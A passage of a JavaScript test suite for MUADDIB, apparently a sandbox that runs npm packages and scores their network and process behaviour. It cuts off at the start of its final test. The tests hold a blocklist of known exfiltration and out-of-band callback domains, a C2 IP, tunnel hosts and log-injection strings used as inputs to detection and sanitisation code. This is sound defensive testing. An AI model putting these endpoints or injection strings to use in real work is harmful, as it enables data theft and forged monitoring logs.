  test('SANDBOX-ALLOWLIST: case insensitive matching', () => {
    assert(classifyDomain('REGISTRY.NPMJS.ORG') === 'safe', 'Upper case safe domain should match');
    assert(classifyDomain('Webhook.Site') === 'blacklisted', 'Mixed case blacklisted should match');
    assert(classifyDomain('ABC.OAST.ONLINE') === 'blacklisted', 'Upper case OAST pattern should match');
  });

  // -- env var extension --

  test('SANDBOX-ALLOWLIST: MUADDIB_SANDBOX_NETWORK_ALLOWLIST env var extends safe list', () => {
    const orig = process.env.MUADDIB_SANDBOX_NETWORK_ALLOWLIST;
    try {
      process.env.MUADDIB_SANDBOX_NETWORK_ALLOWLIST = 'custom-cdn.example.com, my-registry.corp.net';
      assert(classifyDomain('custom-cdn.example.com') === 'safe', 'Custom allowlisted domain should be safe');
      assert(classifyDomain('my-registry.corp.net') === 'safe', 'Custom allowlisted domain should be safe');
      assert(classifyDomain('evil.com') === 'unknown', 'Non-allowlisted domain should still be unknown');
    } finally {
      if (orig === undefined) delete process.env.MUADDIB_SANDBOX_NETWORK_ALLOWLIST;
      else process.env.MUADDIB_SANDBOX_NETWORK_ALLOWLIST = orig;
    }
  });

  // -- scoreFindings integration with classifyDomain --

  test('SANDBOX-NET-ALLOWLIST: blacklisted DNS → sandbox_known_exfil_domain CRITICAL', () => {
    const report = { network: { dns_queries: ['webhook.site'] } };
    const { score, findings } = scoreFindings(report);
    assert(score === 50, 'Blacklisted DNS should score 50, got ' + score);
    const exfilFindings = findings.filter(f => f.type === 'sandbox_known_exfil_domain');
    assert(exfilFindings.length === 1, 'Should have 1 sandbox_known_exfil_domain finding');
    assert(exfilFindings[0].severity === 'CRITICAL', 'Should be CRITICAL severity');
    assert(exfilFindings[0].evidence === 'webhook.site', 'Evidence should be the domain');
  });

  test('SANDBOX-NET-ALLOWLIST: OAST pattern DNS → sandbox_known_exfil_domain CRITICAL', () => {
    const report = { network: { dns_queries: ['abc.oast.live'] } };
    const { score, findings } = scoreFindings(report);
    assert(score === 50, 'OAST pattern DNS should score 50, got ' + score);
    const exfilFindings = findings.filter(f => f.type === 'sandbox_known_exfil_domain');
    assert(exfilFindings.length === 1, 'Should have 1 sandbox_known_exfil_domain finding');
    assert(exfilFindings[0].severity === 'CRITICAL', 'Should be CRITICAL');
  });

  test('SANDBOX-NET-ALLOWLIST: unknown DNS → sandbox_network_outlier HIGH', () => {
    const report = { network: { dns_queries: ['suspicious-cdn.example.com'] } };
    const { score, findings } = scoreFindings(report);
    assert(score === 20, 'Unknown DNS should score 20, got ' + score);
    const outlierFindings = findings.filter(f => f.type === 'sandbox_network_outlier');
    assert(outlierFindings.length === 1, 'Should have 1 sandbox_network_outlier finding');
    assert(outlierFindings[0].severity === 'HIGH', 'Should be HIGH severity');
  });

  test('SANDBOX-NET-ALLOWLIST: tunnel DNS → sandbox_network_outlier HIGH (score 30)', () => {
    const report = { network: { dns_queries: ['abc.ngrok.io'] } };
    const { score, findings } = scoreFindings(report);
    assert(score === 30, 'Tunnel DNS should score 30, got ' + score);
    const outlierFindings = findings.filter(f => f.type === 'sandbox_network_outlier');
    assert(outlierFindings.length === 1, 'Should have 1 sandbox_network_outlier finding');
    assertIncludes(outlierFindings[0].detail, 'tunnel', 'Detail should mention tunnel');
  });

  test('SANDBOX-NET-ALLOWLIST: safe DNS → no finding', () => {
    const report = { network: { dns_queries: ['registry.npmjs.org', 'github.com', 'foo.amazonaws.com'] } };
    const { score, findings } = scoreFindings(report);
    assert(score === 0, 'All safe domains should score 0, got ' + score);
    assert(findings.length === 0, 'Should have 0 findings');
  });

  test('SANDBOX-NET-ALLOWLIST: blacklisted TCP → sandbox_known_exfil_domain CRITICAL', () => {
    const report = { network: { http_connections: [
      { host: '45.148.10.212', port: 443 }
    ] } };
    const { score, findings } = scoreFindings(report);
    assert(score === 50, 'Blacklisted TCP should score 50, got ' + score);
    const exfilFindings = findings.filter(f => f.type === 'sandbox_known_exfil_domain');
    assert(exfilFindings.length === 1, 'Should have 1 exfil finding');
    assert(exfilFindings[0].severity === 'CRITICAL', 'Should be CRITICAL');
  });

  test('SANDBOX-NET-ALLOWLIST: blacklisted TLS → sandbox_known_exfil_domain CRITICAL', () => {
    const report = { network: { tls_connections: [
      { domain: 'oastify.com', ip: '1.2.3.4', port: 443 }
    ] } };
    const { score, findings } = scoreFindings(report);
    assert(score === 50, 'Blacklisted TLS should score 50, got ' + score);
    const exfilFindings = findings.filter(f => f.type === 'sandbox_known_exfil_domain');
    assert(exfilFindings.length === 1, 'Should have 1 exfil finding');
  });

  test('SANDBOX-NET-ALLOWLIST: blacklisted HTTP request → sandbox_known_exfil_domain CRITICAL', () => {
    const report = { network: { http_requests: [
      { method: 'POST', host: 'webhook.site', path: '/abc' }
    ] } };
    const { score, findings } = scoreFindings(report);
    assert(score === 50, 'Blacklisted HTTP should score 50, got ' + score);
    const exfilFindings = findings.filter(f => f.type === 'sandbox_known_exfil_domain');
    assert(exfilFindings.length === 1, 'Should have 1 exfil finding');
    assert(exfilFindings[0].severity === 'CRITICAL', 'Should be CRITICAL');
  });

  test('SANDBOX-NET-ALLOWLIST: mixed blacklisted + safe + unknown in single report', () => {
    const report = { network: {
      dns_queries: ['webhook.site', 'registry.npmjs.org', 'random-cdn.com'],
      http_connections: [{ host: 'github.com', port: 443 }]
    } };
    const { score, findings } = scoreFindings(report);
    // webhook.site → 50, random-cdn.com → 20 = 70
    assert(score === 70, 'Mixed report should score 70, got ' + score);
    const exfil = findings.filter(f => f.type === 'sandbox_known_exfil_domain');
    const outlier = findings.filter(f => f.type === 'sandbox_network_outlier');
    assert(exfil.length === 1, 'Should have 1 exfil finding (webhook.site)');
    assert(outlier.length === 1, 'Should have 1 outlier finding (random-cdn.com)');
  });

  test('SANDBOX-NET-ALLOWLIST: GlassWorm C2 IP in DNS → blacklisted', () => {
    const report = { network: { dns_queries: ['217.69.3.218'] } };
    const { findings } = scoreFindings(report);
    const exfil = findings.filter(f => f.type === 'sandbox_known_exfil_domain');
    assert(exfil.length === 1, 'GlassWorm C2 IP should trigger exfil finding');
  });

  test('SANDBOX-NET-ALLOWLIST: multiple blacklisted domains score caps at 100', () => {
    const report = { network: { dns_queries: [
      'webhook.site', 'oastify.com', 'burpcollaborator.net'
    ] } };
    const { score } = scoreFindings(report);
    // 50 + 50 + 50 = 150 → capped at 100
    assert(score === 100, 'Score should cap at 100, got ' + score);
  });

  // ── Journal lines for sandbox results (findings were kept nowhere but the follow-up webhook) ──
  {
    const { formatSandboxFindings, allRunsInconclusiveFinding, inconclusiveRunReason } = require('../../src/sandbox/index.js');

    test('SANDBOX-LOG: a result line lists type, severity and evidence of each finding, on one line', () => {
      const line = formatSandboxFindings([
        { type: 'suspicious_process', severity: 'CRITICAL', detail: 'Dangerous command spawned: /usr/bin/python3', evidence: '/usr/bin/python3' },
        { type: 'sensitive_file_read', severity: 'CRITICAL', evidence: '/home/sandboxuser/.npmrc\n[MONITOR] forged line' }
      ]);
      assert(line.includes('suspicious_process/CRITICAL: /usr/bin/python3'), 'got ' + line);
      assert(line.includes('sensitive_file_read/CRITICAL: /home/sandboxuser/.npmrc'), 'got ' + line);
      assert(!/[\r\n]/.test(line), 'a newline chosen by the package must not split the journal line, got ' + JSON.stringify(line));
    });

    test('SANDBOX-LOG: a process finding shows its context (launcher, arguments) on the same line', () => {
      const line = formatSandboxFindings([
        { type: 'suspicious_process', severity: 'CRITICAL', evidence: '/bin/python3', context: 'launched by node node-gyp.js; argv: python3 -c\n[MONITOR] forged' }
      ]);
      assert(line.includes('suspicious_process/CRITICAL: /bin/python3 (launched by node node-gyp.js; argv: python3 -c'), 'got ' + line);
      assert(!/[\r\n]/.test(line), 'a newline in the arguments must not split the journal line, got ' + JSON.stringify(line));
    });

    test('SANDBOX-LOG: the result line is bounded (8 findings, 120 characters of evidence each)', () => {
      const many = Array.from({ length: 12 }, (_, i) => ({ type: 't' + i, severity: 'LOW', evidence: 'x'.repeat(500) }));
      const line = formatSandboxFindings(many);
      assert(line.includes('+4 more') && !line.includes('t8/'), 'only the first 8 findings, got ' + line.slice(-60));
      assert(line.length < 8 * 140 + 20, 'evidence is cut at 120 characters, length ' + line.length);
    });

    test('SANDBOX-LOG: all runs INCONCLUSIVE for another cause is not reported as a timeout', () => {
      const runs = [
        { reason: inconclusiveRunReason({ findings: [{ type: 'sandbox_incomplete', detail: 'Entry point require() failed — behavioral analysis incomplete' }] }), timedOut: false },
        { reason: inconclusiveRunReason({ findings: [{ type: 'sandbox_incomplete', detail: 'Entry point require() failed — behavioral analysis incomplete' }] }), timedOut: false }
      ];
      const f = allRunsInconclusiveFinding(runs);
      assert(f.type === 'sandbox_incomplete' && !/exceeded timeout/.test(f.detail) && /Entry point require\(\) failed/.test(f.detail), 'got ' + JSON.stringify(f));
    });

    test('SANDBOX-LOG: all runs timed out keeps the timeout finding', () => {
      const f = allRunsInconclusiveFinding([{ reason: 'Container timeout', timedOut: true }, { reason: 'Container timeout', timedOut: true }]);
      assert(f.type === 'timeout' && /All 2 runs exceeded timeout/.test(f.detail), 'got ' + JSON.stringify(f));
    });
  }

  // A run that ends without a usable report observed nothing: INCONCLUSIVE, never CLEAN.
  // `docker run` is simulated (child_process.spawn replaced before the module is loaded).
  {
    const { EventEmitter } = require('events');
    const cp = require('child_process');
    const modPath = require.resolve('../../src/sandbox/index.js');

    async function runWithFakeDocker(behave, opts = {}) {
      const realExec = cp.execSync;
      if (opts.multi) cp.execSync = () => '';
      const realSpawn = cp.spawn;
      const realLog = console.log;
      if (opts.lines) console.log = (...a) => { opts.lines.push(a.join(' ')); };
      cp.spawn = (cmd, args, opts) => {
        if (cmd !== 'docker' || !Array.isArray(args) || args[0] !== 'run') return realSpawn(cmd, args, opts);
        const p = new EventEmitter();
        p.stdout = new EventEmitter();
        p.stderr = new EventEmitter();
        p.kill = () => true;
        setImmediate(() => behave(p, args));
        return p;
      };
      delete require.cache[modPath];
      try {
        const { runSingleSandbox, runSandbox } = require(modPath);
        if (opts.multi) return await runSandbox('left-pad', { version: '1.3.0', maxRuns: opts.maxRuns || 2, canary: false, signal: opts.signal, profile: opts.profile });
        return await runSingleSandbox('left-pad', { runTimeout: 10000, version: opts.version });
      } finally {
        console.log = realLog;
        cp.spawn = realSpawn;
        cp.execSync = realExec;
        delete require.cache[modPath];
      }
    }
    const reasonOf = (r) => ((r.findings || []).find(f => f.type === 'sandbox_incomplete') || {}).detail || '';
    const EMPTY_REPORT = '{"package":"left-pad","timestamp":"t","mode":"permissive","duration_ms":1,"filesystem":{"created":[],"deleted":[],"modified":[]},"network":{"dns_queries":[],"safe_dns_queries":[],"dns_resolutions":[],"safe_dns_resolutions":[],"http_connections":[],"http_requests":[],"http_bodies":[],"tls_connections":[],"blocked_connections":[]},"processes":{"spawned":[]},"sensitive_files":{"read":[],"written":[]},"install_output":"","entrypoint_output":"[ENTRY_START]\\n","preload_log":"[PRELOAD] INIT: Preload active. TIME_OFFSET=0ms (0.0h). PID=7 (t+3ms)\\n","exit_code":0,"mock_network":{"started":true,"dns_in_path":true}}';

    await asyncTest('SANDBOX-RUN: a container that exits without a report is INCONCLUSIVE with its exit code', async () => {
      const r = await runWithFakeDocker((p) => p.emit('close', 137));
      assert(r.inconclusive === true && r.severity === 'INCONCLUSIVE' && r.score === -1, 'expected INCONCLUSIVE, got ' + r.severity + ' score ' + r.score);
      assert(/code 137/.test(reasonOf(r)) && /without a report/.test(reasonOf(r)), 'reason: ' + reasonOf(r));
    });

    await asyncTest('SANDBOX-RUN: an unreadable report is INCONCLUSIVE', async () => {
      const r = await runWithFakeDocker((p) => { p.stdout.emit('data', Buffer.from('---MUADDIB-REPORT-START---\n{"package":')); p.emit('close', 0); });
      assert(r.inconclusive === true && r.severity === 'INCONCLUSIVE', 'expected INCONCLUSIVE, got ' + r.severity + ' score ' + r.score);
      assert(/report unreadable/i.test(reasonOf(r)), 'reason: ' + reasonOf(r));
    });

    await asyncTest('SANDBOX-RUN: a docker launch error is INCONCLUSIVE', async () => {
      const r = await runWithFakeDocker((p) => p.emit('error', Object.assign(new Error('spawn docker ENOENT'), { code: 'ENOENT' })));
      assert(r.inconclusive === true && r.severity === 'INCONCLUSIVE', 'expected INCONCLUSIVE, got ' + r.severity + ' score ' + r.score);
      assert(/docker launch error/i.test(reasonOf(r)), 'reason: ' + reasonOf(r));
    });

    await asyncTest('SANDBOX-RUN: a complete report with nothing observed stays CLEAN', async () => {
      const r = await runWithFakeDocker((p) => { p.stdout.emit('data', Buffer.from('---MUADDIB-REPORT-START---\n' + EMPTY_REPORT + '\n')); p.emit('close', 0); });
      assert(r.severity === 'CLEAN' && r.score === 0 && !r.inconclusive, 'expected CLEAN, got ' + r.severity + ' score ' + r.score + ' ' + JSON.stringify(r.findings));
    });

    // Up to 7 sandboxes run in parallel: each result line names its package and version.
    const reportWith = (patch) => JSON.stringify(Object.assign(JSON.parse(EMPTY_REPORT), patch));
    await asyncTest('SANDBOX-NPM: extract registry failures before truncation and separate the target', async () => {
      const parser = path.resolve(__dirname, '../../docker/npm-missing.js');
      assert(fs.existsSync(parser), 'missing dependency parser absent');
      const input = [
        'x'.repeat(6500),
        'npm error 404 Not Found - GET https://registry.npmjs.org/@org%2fdep - Not found',
        "npm error 404 The requested resource '@org/dep@^2.0.0' could not be found or you do not have permission to access it.",
        "npm ERR! 404  '@org/dep@^2.0.0' is not in this registry.",
        'npm error notarget No matching version found for other@1.2.3.',
        'npm error 404 Not Found - GET https://registry.npmjs.org/@org%2fonly?token=secret',
        "npm ERR! 404  'left-pad@1.3.0' is not in this registry.",
        "npm ERR! 404  'bad@https://user:secret@host' is not in this registry.",
        'npm error 403 Not Found - GET https://registry.npmjs.org/private',
        'x'.repeat(6500)
      ].join('\n');
      const out = await require(parser)(require('stream').Readable.from([input]), 'left-pad');
      assert(out.missing_dependency.sort().join(',') === '@org/dep@^2.0.0,@org/only@?,other@1.2.3', JSON.stringify(out));
      assert(out.missing_target.join() === 'left-pad@1.3.0', 'target misclassified');
      const range = await require(parser)(require('stream').Readable.from(['npm error notarget No matching version found for pkg@>=1 <2 || 3.']), 'left-pad');
      assert(range.missing_dependency.join() === 'pkg@>=1%20<2%20%7C%7C%203', 'range lost');
    });

    await asyncTest('SANDBOX-NPM: log validated dependencies before truncated evidence', async () => {
      const lines = [];
      const report = reportWith({ exit_code: 1, missing_dependency: ['@org/dep@^2', 'other@1', 'bad\nfake', 'left-pad@1.3.0', 'bad@%0A'], missing_target: ['left-pad@1.3.0'], install_output: 'x'.repeat(5000) });
      await runWithFakeDocker((p) => { p.stdout.emit('data', Buffer.from('---MUADDIB-REPORT-START---\n' + report + '\n')); p.emit('close', 0); }, { lines, version: '1.3.0' });
      const line = lines.find(l => l.includes('INCONCLUSIVE run:')) || '';
      assert(line.includes(' | missing_dependency=@org/dep@^2 | missing_dependency=other@1 | missing_target=left-pad@1.3.0 | evidence:'), 'missing_dependency absent');
      assert(!line.includes('fake') && !line.includes('missing_dependency=left-pad'), 'unsafe or incorrect field');
    });
    await asyncTest('SANDBOX-FALLBACK: failed ETARGET retry keeps its outcome on an inconclusive result', async () => {
      const fb = { reason: 'ETARGET', outcome: 'failure', exit_code: 1, cause: 'EACCES' };
      const report = reportWith({ exit_code: 1, install_output: 'npm error code EACCES', tarball_fallback: fb });
      const lines = [];
      const r = await runWithFakeDocker(p => {
        p.stderr.emit('data', Buffer.from('[SANDBOX] tarball_fall'));
        p.stderr.emit('data', Buffer.from('back event=attempt reason=ETARGET package=left-pad@1.3.0\n'));
        p.stdout.emit('data', Buffer.from('---MUADDIB-REPORT-START---\n' + report + '\n'));
        p.emit('close', 0);
      }, { lines, version: '1.3.0' });
      assert(r.score === -1 && JSON.stringify(r.tarball_fallback) === JSON.stringify(fb), 'missing fallback outcome');
      assert(lines.filter(l => l.includes('tarball_fallback event=attempt')).length === 1, 'split event lost');
    });

    await asyncTest('SANDBOX-FALLBACK: aggregate keeps each attempt even without a winning report', async () => {
      let i = 0;
      const r = await runWithFakeDocker(p => {
        const failed = i++ === 0;
        const tarball_fallback = failed
          ? { reason: 'E404', outcome: 'failure', exit_code: 1, cause: 'EACCES' }
          : { reason: 'ETARGET', outcome: 'success', exit_code: 0 };
        const report = reportWith({ exit_code: tarball_fallback.exit_code, tarball_fallback });
        p.stdout.emit('data', Buffer.from('---MUADDIB-REPORT-START---\n' + report + '\n'));
        p.emit('close', 0);
      }, { multi: true, lines: [] });
      assert(r.all_runs?.[0]?.tarball_fallback?.cause === 'EACCES' && r.all_runs?.[1]?.tarball_fallback?.outcome === 'success', 'missing per-run fallback');
    });

    // A multi-run verdict without a finding is INCONCLUSIVE when any run is: a run that observed
    // nothing is not counted as a clean run.
    // The entry point step reports a date past every time offset, so the +72 h and +168 h runs
    // confirm their offset; only the behaviour under test makes a run inconclusive.
    const shifted = { entrypoint_output: `[ENTRY_START] t=${Date.now() + 8 * 86400000}\n` };
    const emitClean = (p) => { p.stdout.emit('data', Buffer.from('---MUADDIB-REPORT-START---\n' + reportWith(shifted) + '\n')); p.emit('close', 0); };
    const emitInstallFailed = (p) => {
      p.stdout.emit('data', Buffer.from('---MUADDIB-REPORT-START---\n' + reportWith({ ...shifted, exit_code: 1, install_output: 'npm error install failed' }) + '\n'));
      p.emit('close', 0);
    };
    const emitFinding = (p) => { p.stdout.emit('data', Buffer.from('---MUADDIB-REPORT-START---\n' + reportWith({ ...shifted, processes: { spawned: [{ command: '/usr/bin/curl', pid: 7 }] } }) + '\n')); p.emit('close', 0); };
    const runsOf = (...behaviours) => { let i = 0; return (p) => behaviours[Math.min(i++, behaviours.length - 1)](p); };

    await asyncTest('SANDBOX-MULTI: a clean run then a run without a report is INCONCLUSIVE', async () => {
      const r = await runWithFakeDocker(runsOf(emitClean, (p) => p.emit('close', 137)), { multi: true, lines: [] });
      assert(r.severity === 'INCONCLUSIVE' && r.score === -1 && r.inconclusive === true, 'expected INCONCLUSIVE, got ' + r.severity + ' score ' + r.score);
      assert(/1 of 2 runs inconclusive/.test(reasonOf(r)) && /code 137/.test(reasonOf(r)), 'reason: ' + reasonOf(r));
    });

    await asyncTest('SANDBOX-MULTI: one failed install among three runs is INCONCLUSIVE', async () => {
      const r = await runWithFakeDocker(runsOf(emitClean, emitInstallFailed, emitClean), { multi: true, maxRuns: 3, lines: [] });
      assert(r.severity === 'INCONCLUSIVE' && r.score === -1, 'expected INCONCLUSIVE, got ' + r.severity + ' score ' + r.score);
      assert(/1 of 3 runs inconclusive/.test(reasonOf(r)), 'reason: ' + reasonOf(r));
      assert(r.all_runs?.length === 3 && r.all_runs[1].score === -1, 'per-run results lost');
    });

    await asyncTest('SANDBOX-MULTI: three clean runs stay CLEAN', async () => {
      const r = await runWithFakeDocker(emitClean, { multi: true, maxRuns: 3, lines: [] });
      assert(r.severity === 'CLEAN' && r.score === 0 && !r.inconclusive, 'expected CLEAN, got ' + r.severity + ' score ' + r.score);
    });

    await asyncTest('SANDBOX-MULTI: a finding in one run is kept when another run is inconclusive', async () => {
      const r = await runWithFakeDocker(runsOf(emitFinding, (p) => p.emit('close', 137)), { multi: true, lines: [] });
      assert(r.score > 0 && r.severity !== 'INCONCLUSIVE', 'expected the finding score, got ' + r.severity + ' score ' + r.score);
      assert(r.score >= 20 && !r.inconclusive, 'a finding at the alert level stays conclusive, got ' + JSON.stringify({ score: r.score, inconclusive: r.inconclusive }));
    });

    // A finding under the alert level (20) next to a run that observed nothing: the score is kept,
    // the result says which runs are missing and is read as INCONCLUSIVE. Attack: one unknown
    // process at +0 h (MEDIUM 15) and memory saturated at +72 h, where the payload would act.
    const unknown15 = { ...shifted, processes: { spawned: [{ command: '/usr/local/bin/esbuild', pid: 7 }] } };
    const emitUnknown15 = (p) => { p.stdout.emit('data', Buffer.from('---MUADDIB-REPORT-START---\n' + reportWith(unknown15) + '\n')); p.emit('close', 0); };
    const partialLow = () => runWithFakeDocker(runsOf(emitUnknown15, (p) => p.emit('close', 137)), { multi: true, lines: [] });

    await asyncTest('SANDBOX-MULTI: MEDIUM 15 at +0 h then a killed run at +72 h keeps 15 and is INCONCLUSIVE', async () => {
      const r = await partialLow();
      assert(r.score === 15, 'score kept, got ' + r.score);
      assert(r.inconclusive === true && r.severity === 'INCONCLUSIVE', 'expected inconclusive, got ' + JSON.stringify({ severity: r.severity, inconclusive: r.inconclusive }));
      const types = (r.findings || []).map(f => f.type);
      assert(types.includes('unknown_process') && types.includes('sandbox_incomplete'), 'findings: ' + types.join(','));
      assert(/1 of 2 runs inconclusive/.test(reasonOf(r)), 'reason: ' + reasonOf(r));
    });

    await asyncTest('SANDBOX-MULTI: MEDIUM 15 at +0 h then an abort before +72 h is INCONCLUSIVE', async () => {
      const ac = new AbortController();
      // Abort once run 1 has its result (its result line), before run 2 starts: the deferred
      // ceiling cutting the loop between two runs.
      const lines = [];
      lines.push = (l) => { if (/Run result:/.test(l)) ac.abort(); return Array.prototype.push.call(lines, l); };
      const r = await runWithFakeDocker(emitUnknown15, { multi: true, maxRuns: 3, signal: ac.signal, lines });
      assert(r.score === 15 && r.inconclusive === true && r.severity === 'INCONCLUSIVE', 'got ' + JSON.stringify({ score: r.score, severity: r.severity, inconclusive: r.inconclusive }));
      assert(r.all_runs.length === 1 && /2 of 3 runs not started/.test(reasonOf(r)), 'reason: ' + reasonOf(r));
    });

    await asyncTest('SANDBOX-MULTI: MEDIUM 15 in every run stays a conclusive 15', async () => {
      const r = await runWithFakeDocker(emitUnknown15, { multi: true, lines: [] });
      assert(r.score === 15 && !r.inconclusive && r.severity !== 'INCONCLUSIVE', 'got ' + JSON.stringify({ score: r.score, severity: r.severity, inconclusive: r.inconclusive }));
    });

    await asyncTest('SANDBOX-MULTI: consumers - the partial 15 is never a ML label, a clean marker or a sandbox verdict', async () => {
      const r = await partialLow();
      const { classifySandboxOutcome } = require('../../src/monitor/queue.js');
      for (const staticScore of [5, 25, 75]) {
        const o = classifySandboxOutcome({ staticClean: false, sandboxResult: r, hasHCThreats: false, isDormant: false, staticScore });
        assert(o === 'inconclusive_timeout', `static ${staticScore}: got ${o}`);
      }
      const { applySandboxVerdict } = require('../../src/scoring.js');
      const scan = { summary: { riskScore: 25 } };
      const v = applySandboxVerdict(scan, r);
      assert(v && v.verdict === 'INCONCLUSIVE' && v.newScore === 25, 'scoring: ' + JSON.stringify(v));
      const wh = require('../../src/monitor/webhook.js');
      const result = { threats: [{ type: 'obfuscation_detected', severity: 'MEDIUM', file: 'cli.js' }], summary: { riskScore: 25, total: 1, medium: 1 } };
      const data = wh.buildAlertData('left-pad', '1.3.0', 'npm', result, r);
      assert(data.sandbox && data.sandbox.score === 15, 'the sandbox data stays in the alert: ' + JSON.stringify(data.sandbox));
      const url = process.env.MUADDIB_WEBHOOK_URL;
      delete process.env.MUADDIB_WEBHOOK_URL;
      const logs = [];
      const orig = console.log;
      console.log = (...a) => { logs.push(a.join(' ')); };
      try {
        await wh.trySendWebhook('left-pad', '1.3.0', 'npm', result, r, null, null);
      } finally {
        console.log = orig;
        if (url !== undefined) process.env.MUADDIB_WEBHOOK_URL = url;
      }
      assert(!logs.some(l => /sandbox clean|DORMANT SUSPECT/.test(l)), 'read as sandbox clean: ' + logs.join(' | '));
    });

    // The deferred queue runs the real runSandbox (three runs for a T1a item): a clean run then a
    // killed run is logged INCONCLUSIVE there too. Child process: the queue and its state files
    // stay out of this process; `docker run` is simulated as above.
    const deferredVerdict = (killSecondRun, firstRun = {}) => {
      const os = require('os');
      const { spawnSync } = require('child_process');
      const base = fs.mkdtempSync(path.join(os.tmpdir(), 'sandbox-deferred-partial-'));
      const driver = `
        const { EventEmitter } = require('events');
        const cp = require('child_process');
        cp.execSync = () => '';
        const report = ${JSON.stringify(reportWith(shifted))};
        const first = ${JSON.stringify(reportWith({ ...shifted, ...firstRun }))};
        let n = 0;
        cp.spawn = (cmd, args) => {
          const p = new EventEmitter(); p.stdout = new EventEmitter(); p.stderr = new EventEmitter(); p.kill = () => true;
          const run = ++n;
          setImmediate(() => {
            if (cmd === 'docker' && args[0] === 'run' && !(${killSecondRun} && run === 2)) p.stdout.emit('data', Buffer.from('---MUADDIB-REPORT-START---\\n' + (run === 1 ? first : report) + '\\n'));
            p.emit('close', cmd === 'docker' && args[0] === 'run' && ${killSecondRun} && run === 2 ? 137 : 0);
          });
          return p;
        };
        const d = require(${JSON.stringify(path.join(__dirname, '../../src/monitor/deferred-sandbox.js'))});
        d.getDeferredQueue().push({ name: 'left-pad', version: '1.3.0', ecosystem: 'npm', tier: '1a', riskScore: 45, tarballUrl: 'https://r/x.tgz',
          enqueuedAt: Date.now(), staticResult: { threats: [], summary: {} }, npmRegistryMeta: null, retries: 0 });
        d.processDeferredItem({}).then(() => process.exit(0), (e) => { console.log('FAIL ' + e.message); process.exit(1); });`;
      const env = { ...process.env, MUADDIB_DATA_DIR: path.join(base, 'data'), MUADDIB_ARCHIVE_DIR: path.join(base, 'arch'), MUADDIB_MONITOR_CANARY: 'false' };
      delete env.MUADDIB_LAUNCHER;
      try {
        return spawnSync(process.execPath, ['-e', driver], { encoding: 'utf8', env, timeout: 60000 });
      } finally {
        fs.rmSync(base, { recursive: true, force: true });
      }
    };

    test('SANDBOX-MULTI: deferred queue - three clean runs are logged CLEAN (control)', () => {
      const out = deferredVerdict(false);
      assert(out.status === 0, `child failed: ${out.stdout} ${out.stderr}`);
      assert(/Run 3\/3/.test(out.stdout), 'a T1a item runs the three offsets: ' + out.stdout);
      assert(/\[DEFERRED\] CLEAN: left-pad@1\.3\.0/.test(out.stdout), 'expected CLEAN: ' + out.stdout);
    });

    test('SANDBOX-MULTI: deferred queue - a clean run then a killed run is logged INCONCLUSIVE', () => {
      const out = deferredVerdict(true);
      assert(out.status === 0, `child failed: ${out.stdout} ${out.stderr}`);
      assert(/\[DEFERRED\] INCONCLUSIVE: left-pad@1\.3\.0/.test(out.stdout), 'expected INCONCLUSIVE: ' + out.stdout);
      assert(!/\[DEFERRED\] CLEAN:/.test(out.stdout), 'never CLEAN: ' + out.stdout);
    });

    test('SANDBOX-MULTI: deferred queue - MEDIUM 15 then a killed run keeps the follow-up path, never CLEAN', () => {
      const out = deferredVerdict(true, unknown15);
      assert(out.status === 0, `child failed: ${out.stdout} ${out.stderr}`);
      assert(/SANDBOX COMPLETE: left-pad@1\.3\.0 -> score=15, severity=INCONCLUSIVE/.test(out.stdout), 'expected 15 INCONCLUSIVE: ' + out.stdout);
      assert(/\[DEFERRED\] BELOW FOLLOW-UP THRESHOLD: left-pad@1\.3\.0/.test(out.stdout), 'follow-up path kept: ' + out.stdout);
      assert(!/\[DEFERRED\] CLEAN:/.test(out.stdout), 'never CLEAN: ' + out.stdout);
    });

    // Out of memory (code 137) or of disk (ENOSPC at the install) in an ordinary run: the next
    // runs would fail the same way at the same limits. The ordinary analysis stops there and the
    // package goes to the escalation profile, which runs the planned time offsets again.
    const emitEnospc = (p) => {
      p.stdout.emit('data', Buffer.from('---MUADDIB-REPORT-START---\n' + reportWith({ ...shifted, exit_code: 1, install_output: 'npm error code ENOSPC\nnpm error syscall write\nnpm error errno -28\nnpm error nospc ENOSPC: no space left on device, write' }) + '\n'));
      p.emit('close', 0);
    };
    const kill137 = (p) => p.emit('close', 137);
    const memOf = (args) => (args.find(a => /^--memory=/.test(a)) || '').slice(9);

    await asyncTest('SANDBOX-ESCALATE: out of memory at run 1 stops the ordinary runs and asks for escalation', async () => {
      const seen = [];
      const r = await runWithFakeDocker((p, args) => { seen.push(memOf(args)); kill137(p); }, { multi: true, maxRuns: 3, lines: [] });
      assert(seen.length === 1, 'runs started: ' + seen.length);
      assert(r.severity === 'INCONCLUSIVE' && r.score === -1, 'got ' + r.severity);
      assert(r.escalate && r.escalate.cause === '137' && r.escalate.plannedRuns === 3, 'escalate: ' + JSON.stringify(r.escalate));
    });

    await asyncTest('SANDBOX-ESCALATE: out of disk at run 2 (after a clean run) asks for escalation', async () => {
      const r = await runWithFakeDocker(runsOf(emitClean, emitEnospc, emitClean), { multi: true, maxRuns: 3, lines: [] });
      assert(r.all_runs.length === 2 && r.severity === 'INCONCLUSIVE', 'runs ' + r.all_runs.length + ' ' + r.severity);
      assert(r.escalate && r.escalate.cause === 'ENOSPC' && r.escalate.plannedRuns === 3, 'escalate: ' + JSON.stringify(r.escalate));
    });

    await asyncTest('SANDBOX-ESCALATE: a finding at the alert level stands, no escalation', async () => {
      const r = await runWithFakeDocker(runsOf(emitFinding, kill137), { multi: true, lines: [] });
      assert(r.score >= 20 && !r.escalate, 'got ' + r.score + ' ' + JSON.stringify(r.escalate));
    });

    await asyncTest('SANDBOX-ESCALATE: another inconclusive run (no report, exit 1) does not ask for escalation', async () => {
      const r = await runWithFakeDocker(runsOf(emitClean, (p) => p.emit('close', 1)), { multi: true, lines: [] });
      assert(r.severity === 'INCONCLUSIVE' && !r.escalate, JSON.stringify(r.escalate));
    });

    await asyncTest('SANDBOX-ESCALATE: in the escalation profile an exhausted run is marked, never escalated again', async () => {
      const seen = [];
      const r = await runWithFakeDocker((p, args) => { seen.push(memOf(args)); kill137(p); }, { multi: true, maxRuns: 3, profile: 'escalation', lines: [] });
      assert(seen.length === 1 && seen[0] === '1024m', 'runs ' + JSON.stringify(seen));
      assert(r.severity === 'INCONCLUSIVE' && r.resourceLimited === '137' && !r.escalate, JSON.stringify({ rl: r.resourceLimited, e: r.escalate }));
    });

    // The attack: memory saturated on purpose at +0 h, the payload acts at +72 h only. The
    // ordinary analysis is INCONCLUSIVE and asks for escalation; the escalation runs every planned
    // offset at the high limits and sees the +72 h behaviour.
    await asyncTest('SANDBOX-ESCALATE: attack - saturation at +0 h, payload at +72 h, seen by the escalation', async () => {
